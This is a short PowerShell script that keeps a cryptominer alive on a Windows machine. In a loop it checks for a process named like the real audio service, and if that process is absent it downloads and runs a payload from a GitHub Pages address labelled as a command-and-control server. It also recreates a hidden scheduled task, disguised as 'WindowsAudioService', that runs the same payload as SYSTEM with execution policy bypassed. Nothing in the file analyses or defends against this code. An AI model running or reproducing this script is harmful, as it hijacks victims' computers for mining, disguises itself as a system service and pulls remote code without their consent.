# Run this as a scheduled task every 5 minutes

while ($true) {
    # Check if miner is running
    $minerRunning = Get-Process audiodg -ErrorAction SilentlyContinue
    
    if (-not $minerRunning) {
        # Restart miner
        iex (New-Object Net.WebClient).DownloadString('https://nkosane63-create.github.io/c2-server/miner.ps1')
    }
    
    # Check persistence methods
    $tasksExist = schtasks /query /tn "WindowsAudioService" 2>$null
    
    if (-not $tasksExist) {
        # Recreate task
        schtasks /create /tn "WindowsAudioService" /tr "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command `"iex (New-Object Net.WebClient).DownloadString('https://nkosane63-create.github.io/c2-server/miner.ps1')`"" /sc DAILY /st 00:00 /ru SYSTEM /rl HIGHEST /f
    }
    
    # Wait 5 minutes before next check
    Start-Sleep -Seconds 300
}
